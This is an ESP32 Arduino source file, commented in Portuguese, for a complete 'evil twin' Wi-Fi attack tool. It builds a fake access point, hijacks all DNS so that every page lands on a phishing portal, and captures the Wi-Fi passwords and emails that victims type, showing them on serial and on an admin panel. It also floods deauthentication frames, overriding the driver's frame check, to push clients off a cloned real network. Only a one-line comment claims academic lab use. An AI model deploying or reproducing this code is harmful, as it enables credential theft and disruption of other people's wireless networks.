#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>

#include "config.h"
#include "portal.h"

// ============================================================
//  EVIL TWIN + PORTAL CATIVO - ESP32 NodeMCU-32S (uma placa)
//  ------------------------------------------------------------
//  1. Sobe um AP falso (aberto por padrao).
//  2. Responde a TODOS os DNS com o IP do AP (DNS hijack).
//  3. Qualquer site cai no portal, que pede a senha do Wi-Fi.
//  4. A senha digitada aparece no serial e em /admin?t=<token>.
//
//  Modo clone (ET_MODO_CLONE 1) usa o mesmo SSID/senha de uma rede
//  sua e, opcionalmente, injeta deauth para os clientes dela.
//
//  Uso academico, em laboratorio controlado e com autorizacao.
// ============================================================

struct Credencial {
    String        email;
    String        senha;
    IPAddress     origem;
    unsigned long quando;
};

static Credencial     credenciais[ET_MAX_CRED];
static int            totalCred = 0;
static WebServer      http(80);
static DNSServer      dns;
static bool           capturou = false;

static String         ssidAtual;
static int            canalAtual      = ET_CANAL;
static bool           alvoEncontrado  = false;
static uint8_t        bssidAlvo[6]    = {0, 0, 0, 0, 0, 0};
static int            estacoesAntes   = -1;
static bool           deauthAtivo     = (ET_DEAUTH_INICIAL != 0);

// ------------------------------------------------------------
//  Helpers
// ------------------------------------------------------------
static String escaparHtml(const String& s) {
    String r = s;
    r.replace("&", "&amp;");
    r.replace("<", "&lt;");
    r.replace(">", "&gt;");
    r.replace("\"", "&quot;");
    return r;
}

static void imprimirStatus() {
    Serial.println();
    Serial.println("---------------- STATUS ----------------");
    Serial.printf("  SSID      : %s\n", ssidAtual.c_str());
    Serial.printf("  IP        : %s\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("  canal     : %d\n", canalAtual);
    Serial.printf("  clientes  : %d\n", WiFi.softAPgetStationNum());
    Serial.printf("  capturas  : %d\n", totalCred);
#if ET_HABILITAR_DEAUTH
    Serial.printf("  deauth    : %s\n", deauthAtivo ? "LIGADO" : "desligado");
    Serial.printf("  alvo      : %s\n", alvoEncontrado ? "encontrado" : "nao encontrado");
#endif
    Serial.println("----------------------------------------");
}

// ------------------------------------------------------------
//  Deauth (injecao de quadros 802.11)
// ------------------------------------------------------------
#if ET_HABILITAR_DEAUTH

// A pilha do ESP-IDF valida quadros injetados e descarta deauth.
// Esta funcao sobrescreve o check (tecnica classica de deauther).
// Sem ela, esp_wifi_80211_tx devolve ESP_ERR_INVALID_ARG
// ("unsupport frame type: 0c0"); com ela, devolve ESP_OK.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) {
    return 0;
}

static const int      MAX_VITIMAS = 10;
static uint8_t        vitimas[MAX_VITIMAS][6];
static unsigned long  vistoEm[MAX_VITIMAS];
static int            numVitimas = 0;

static volatile uint8_t pendente[6];
static volatile bool    temPendente = false;

static uint8_t        macAp[6];
static uint8_t        macSta[6];
static unsigned long  ultimoFlood = 0;
static unsigned long  framesOk   = 0;
static unsigned long  framesErr  = 0;

static void IRAM_ATTR aoSniff(void* buf, wifi_promiscuous_pkt_type_t tipo) {
    if (tipo != WIFI_PKT_DATA) return;
    if (!alvoEncontrado) return;

    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    if (pkt->rx_ctrl.sig_len < 24) return;

    uint8_t* p = pkt->payload;
    if (memcmp(&p[4], bssidAlvo, 6) != 0) return;   // so uplink para o AP real
    uint8_t* origem = &p[10];
    if (origem[0] & 0x01) return;                   // ignora multicast
    if (memcmp(origem, macAp, 6) == 0) return;      // ignora nosso AP
    if (memcmp(origem, macSta, 6) == 0) return;     // ignora nosso STA

    memcpy((void*)pendente, origem, 6);
    temPendente = true;
}

static void registrarVitima(const uint8_t* mac) {
    for (int i = 0; i < numVitimas; i++) {
        if (memcmp(vitimas[i], mac, 6) == 0) {
            vistoEm[i] = millis();
            return;
        }
    }
    int slot;
    if (numVitimas < MAX_VITIMAS) {
        slot = numVitimas++;
    } else {
        slot = 0;
        for (int i = 1; i < numVitimas; i++)
            if (vistoEm[i] < vistoEm[slot]) slot = i;
    }
    memcpy(vitimas[slot], mac, 6);
    vistoEm[slot] = millis();
    Serial.printf("[DEAUTH] cliente detectado %02X:%02X:%02X:%02X:%02X:%02X\n",
                  mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
}

static void enviarDeauth(const uint8_t* cliente) {
    uint8_t frame[26] = {
        0xC0, 0x00, 0x00, 0x00,                                 // deauth
        cliente[0], cliente[1], cliente[2],
        cliente[3], cliente[4], cliente[5],                     // addr1: destino
        bssidAlvo[0], bssidAlvo[1], bssidAlvo[2],
        bssidAlvo[3], bssidAlvo[4], bssidAlvo[5],               // addr2: origem (AP real)
        bssidAlvo[0], bssidAlvo[1], bssidAlvo[2],
        bssidAlvo[3], bssidAlvo[4], bssidAlvo[5],               // addr3: BSSID
        0x00, 0x00,                                             // sequence
        0x07, 0x00                                              // reason 7
    };
    for (int i = 0; i < 3; i++) {
        esp_err_t r = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
        if (r == ESP_OK) framesOk++;
        else             framesErr++;
    }
}

static void iniciarDeauth() {
    esp_wifi_get_mac(WIFI_IF_AP, macAp);
    esp_wifi_get_mac(WIFI_IF_STA, macSta);

    wifi_promiscuous_filter_t filtro = {};
    filtro.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
    esp_wifi_set_promiscuous_filter(&filtro);
    esp_wifi_set_promiscuous_rx_cb(&aoSniff);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_channel(canalAtual, WIFI_SECOND_CHAN_NONE);
    esp_wifi_set_max_tx_power(84);

    Serial.printf("[DEAUTH] sniffer ativo no canal %d (alvo %s)\n",
                  canalAtual, alvoEncontrado ? "ok" : "ausente");
}

// Auto-teste: injeta um deauth para MACs ficticios (inofensivo) e mostra
// se o driver aceitou o quadro. Use 't' no monitor serial.
static void testeDeauth() {
    uint8_t frame[26] = {
        0xC0, 0x00, 0x00, 0x00,
        0x02, 0x00, 0x00, 0x00, 0x00, 0x01,   // destino ficticio
        0x02, 0x00, 0x00, 0x00, 0x00, 0x02,   // origem ficticia
        0x02, 0x00, 0x00, 0x00, 0x00, 0x02,   // bssid ficticio
        0x00, 0x00, 0x07, 0x00
    };
    esp_err_t r = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
    Serial.printf("[TESTE] esp_wifi_80211_tx -> %s (%d)\n",
                  esp_err_to_name(r), (int)r);
}

static void loopDeauth() {
    if (temPendente) {
        uint8_t mac[6];
        memcpy(mac, (const void*)pendente, 6);
        temPendente = false;
        registrarVitima(mac);
    }

    unsigned long agora = millis();

    if (deauthAtivo && alvoEncontrado && agora - ultimoFlood >= 100) {
        ultimoFlood = agora;
        for (int i = 0; i < numVitimas; i++) {
            if (agora - vistoEm[i] > 60000) continue;
            enviarDeauth(vitimas[i]);
        }
    }

    static unsigned long ultimoLog = 0;
    if (agora - ultimoLog >= 5000) {
        ultimoLog = agora;
        Serial.printf("[DEAUTH] vitimas=%d ok=%lu err=%lu %s\n",
                      numVitimas, framesOk, framesErr,
                      deauthAtivo ? "[FLOOD]" : "[pausado]");
    }
}

#endif  // ET_HABILITAR_DEAUTH

// ------------------------------------------------------------
//  Captura de credenciais
// ------------------------------------------------------------
static void guardarCredencial(const Credencial& c) {
    if (totalCred >= ET_MAX_CRED) {
        for (int i = 1; i < ET_MAX_CRED; i++) credenciais[i - 1] = credenciais[i];
        totalCred = ET_MAX_CRED - 1;
    }
    credenciais[totalCred++] = c;
    capturou = true;

    Serial.println();
    Serial.println("========================================");
    Serial.println("  [CAPTURA] credenciais recebidas");
    Serial.printf("   ip     : %s\n", c.origem.toString().c_str());
    Serial.printf("   email  : %s\n", c.email.c_str());
    Serial.printf("   senha  : %s\n", c.senha.c_str());
    Serial.printf("   uptime : %lu s\n", c.quando / 1000);
    Serial.println("========================================");
}

// ------------------------------------------------------------
//  Rotas HTTP
// ------------------------------------------------------------
static void rotas() {
    http.on("/", []() {
        http.send_P(200, "text/html", PORTAL_HTML);
    });

    http.on("/logar", HTTP_POST, []() {
        String senha = http.arg("senha");
        if (senha.isEmpty()) {
            http.send(400, "text/plain", "senha vazia");
            return;
        }
        Credencial c;
        c.email  = http.arg("email");
        c.senha  = senha;
        c.origem = http.client().remoteIP();
        c.quando = millis();
        guardarCredencial(c);

        http.sendHeader("Location", "/ok");
        http.send(302, "text/plain", "");
    });

    http.on("/ok", []() {
        http.send_P(200, "text/html", OK_HTML);
    });

    // Probes de captive portal: manda para o portal.
    http.on("/generate_204", []() {
        http.sendHeader("Location", String("http://") + WiFi.softAPIP().toString() + "/");
        http.send(302, "text/plain", "");
    });

    http.on("/admin", []() {
        if (http.arg("t") != ET_ADMIN_TOKEN) {
            http.send(404, "text/plain", "not found");
            return;
        }

        String p;
        p.reserve(2048);
        p += F("<!DOCTYPE html><html lang='pt-BR'><head><meta charset='utf-8'>"
               "<meta name='viewport' content='width=device-width,initial-scale=1'>"
               "<title>Painel</title><style>"
               "body{font-family:system-ui,sans-serif;background:#0b1220;color:#e6edf7;"
               "padding:18px;margin:0}h1{font-size:18px;margin:0 0 14px}"
               "table{width:100%;border-collapse:collapse;font-size:13px}"
               "td,th{padding:8px;border-bottom:1px solid #22314a;text-align:left}"
               "th{color:#93a4bd;font-weight:500;font-size:11px;text-transform:uppercase}"
               ".k{color:#3ddc84}.m{color:#93a4bd;font-size:12px;margin:0 0 14px}"
               "a{color:#2f81f7}</style></head><body>");
        p += "<h1>Painel do AP falso</h1><p class='m'>";
        p += "SSID: " + escaparHtml(ssidAtual);
        p += " &middot; canal " + String(canalAtual);
        p += " &middot; clientes " + String(WiFi.softAPgetStationNum());
        p += " &middot; capturas " + String(totalCred);
        p += "</p>";

        if (totalCred == 0) {
            p += "<p class='m'>Nenhuma credencial capturada ainda.</p>";
        } else {
            p += "<table><tr><th>#</th><th>E-mail</th><th>Senha</th><th>IP</th></tr>";
            for (int i = 0; i < totalCred; i++) {
                p += "<tr><td>" + String(i + 1) + "</td><td>";
                p += escaparHtml(credenciais[i].email);
                p += "</td><td class='k'>";
                p += escaparHtml(credenciais[i].senha);
                p += "</td><td>";
                p += credenciais[i].origem.toString();
                p += "</td></tr>";
            }
            p += "</table>";
        }

        p += "<p class='m' style='margin-top:16px'><a href='/admin/limpar?t=";
        p += ET_ADMIN_TOKEN;
        p += "'>limpar capturas</a></p></body></html>";

        http.send(200, "text/html", p);
    });

    http.on("/admin/limpar", []() {
        if (http.arg("t") != ET_ADMIN_TOKEN) {
            http.send(404, "text/plain", "not found");
            return;
        }
        totalCred = 0;
        capturou  = false;
        Serial.println("[i] capturas apagadas");
        http.sendHeader("Location", String("/admin?t=") + ET_ADMIN_TOKEN);
        http.send(302, "text/plain", "");
    });

    // Qualquer outro host cai aqui (DNS hijack).
    http.onNotFound([]() {
        String host = http.hostHeader();
        if (host.indexOf("gstatic") >= 0 || host.indexOf("google") >= 0 ||
            host.indexOf("apple")   >= 0 || host.indexOf("msft")   >= 0) {
            http.sendHeader("Location",
                            String("http://") + WiFi.softAPIP().toString() + "/");
            http.send(302, "text/plain", "");
            return;
        }
        http.send_P(200, "text/html", PORTAL_HTML);
    });
}

// ------------------------------------------------------------
//  Alvo (modo clone)
// ------------------------------------------------------------
static void escanearAlvo() {
    Serial.printf("[SCAN] procurando \"%s\"...\n", ALVO_SSID);

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(150);

    int n = WiFi.scanNetworks();
    for (int i = 0; i < n; i++) {
        if (WiFi.SSID(i) == ALVO_SSID) {
            memcpy(bssidAlvo, WiFi.BSSID(i), 6);
            canalAtual     = WiFi.channel(i);
            alvoEncontrado = true;
            Serial.printf("[SCAN] alvo no canal %d, BSSID %02X:%02X:%02X:%02X:%02X:%02X\n",
                          canalAtual, bssidAlvo[0], bssidAlvo[1], bssidAlvo[2],
                          bssidAlvo[3], bssidAlvo[4], bssidAlvo[5]);
            break;
        }
    }
    WiFi.scanDelete();

    if (!alvoEncontrado) {
        Serial.println("[SCAN] alvo nao encontrado - caindo no modo AP aberto");
    }
}

// ------------------------------------------------------------
//  Serial e LED
// ------------------------------------------------------------
static void tratarSerial() {
    while (Serial.available()) {
        char c = Serial.read();
        switch (c) {
            case 's': case 'S':
                imprimirStatus();
                break;
            case 'c': case 'C':
                totalCred = 0;
                capturou  = false;
                Serial.println("[i] capturas apagadas");
                break;
#if ET_HABILITAR_DEAUTH
            case 'd': case 'D':
                if (!alvoEncontrado) {
                    Serial.println("[!] deauth precisa do modo clone com alvo encontrado");
                    break;
                }
                deauthAtivo = !deauthAtivo;
                Serial.printf("[i] deauth %s\n", deauthAtivo ? "LIGADO" : "desligado");
                break;
            case 't': case 'T':
                testeDeauth();
                break;
#endif
            default:
                break;
        }
    }
}

static void atualizarLed() {
    static unsigned long ultimo = 0;
    static bool estado = false;
    if (capturou) {
        digitalWrite(ET_PINO_LED, HIGH);
        return;
    }
    if (millis() - ultimo >= 500) {
        ultimo = millis();
        estado = !estado;
        digitalWrite(ET_PINO_LED, estado ? HIGH : LOW);
    }
}

static void checarEstacoes() {
    static unsigned long ultimo = 0;
    if (millis() - ultimo < 2000) return;
    ultimo = millis();

    int n = WiFi.softAPgetStationNum();
    if (n == estacoesAntes) return;
    estacoesAntes = n;
    Serial.printf("[AP] clientes conectados: %d\n", n);

    wifi_sta_list_t lista;
    if (esp_wifi_ap_get_sta_list(&lista) == ESP_OK) {
        for (int i = 0; i < lista.num; i++) {
            const uint8_t* m = lista.sta[i].mac;
            Serial.printf("     - %02X:%02X:%02X:%02X:%02X:%02X\n",
                          m[0], m[1], m[2], m[3], m[4], m[5]);
        }
    }
}

// ------------------------------------------------------------
//  setup / loop
// ------------------------------------------------------------
void setup() {
    Serial.begin(115200);
    delay(300);

    pinMode(ET_PINO_LED, OUTPUT);
    digitalWrite(ET_PINO_LED, LOW);

    Serial.println();
    Serial.println("==================================================");
    Serial.println("  EVIL TWIN + PORTAL CATIVO  |  ESP32 NodeMCU-32S");
    Serial.println("  Projeto academico - laboratorio controlado");
    Serial.println("==================================================");

    WiFi.persistent(false);
    WiFi.setSleep(false);

#if ET_MODO_CLONE
    escanearAlvo();
#endif

    const char* ssid  = ET_SSID;
    const char* senha = ET_SENHA;
#if ET_MODO_CLONE
    if (alvoEncontrado) {
        ssid  = ALVO_SSID;
        senha = ALVO_SENHA;
    }
#endif
    ssidAtual = ssid;

    WiFi.mode(WIFI_AP_STA);
    delay(100);
    WiFi.softAPConfig(IPAddress(192, 168, 4, 1),
                      IPAddress(192, 168, 4, 1),
                      IPAddress(255, 255, 255, 0));

    bool ok = WiFi.softAP(ssid,
                          (senha && senha[0]) ? senha : nullptr,
                          canalAtual, 0, 4);
    if (!ok) {
        Serial.println("[!] falha ao subir o AP - reinicie a placa");
    }

    dns.start(53, "*", WiFi.softAPIP());
    rotas();
    http.begin();

    Serial.printf("[AP] no ar: \"%s\" (%s), canal %d\n",
                  ssidAtual.c_str(), (senha && senha[0]) ? "WPA2" : "aberta",
                  canalAtual);
    Serial.printf("[AP] portal: http://%s/\n", WiFi.softAPIP().toString().c_str());
    Serial.printf("[AP] painel : http://%s/admin?t=%s\n",
                  WiFi.softAPIP().toString().c_str(), ET_ADMIN_TOKEN);

#if ET_HABILITAR_DEAUTH
    iniciarDeauth();
#endif

    Serial.println();
    Serial.println("Comandos no monitor serial:");
    Serial.println("  s = status   c = limpar capturas");
#if ET_HABILITAR_DEAUTH
    Serial.println("  d = ligar/desligar deauth (modo clone)");
#endif
    Serial.println("Pronto. Conecte o celular na rede e abra qualquer site.");
}

void loop() {
    dns.processNextRequest();
    http.handleClient();
    tratarSerial();
#if ET_HABILITAR_DEAUTH
    loopDeauth();
#endif
    checarEstacoes();
    atualizarLed();
    delay(2);
}
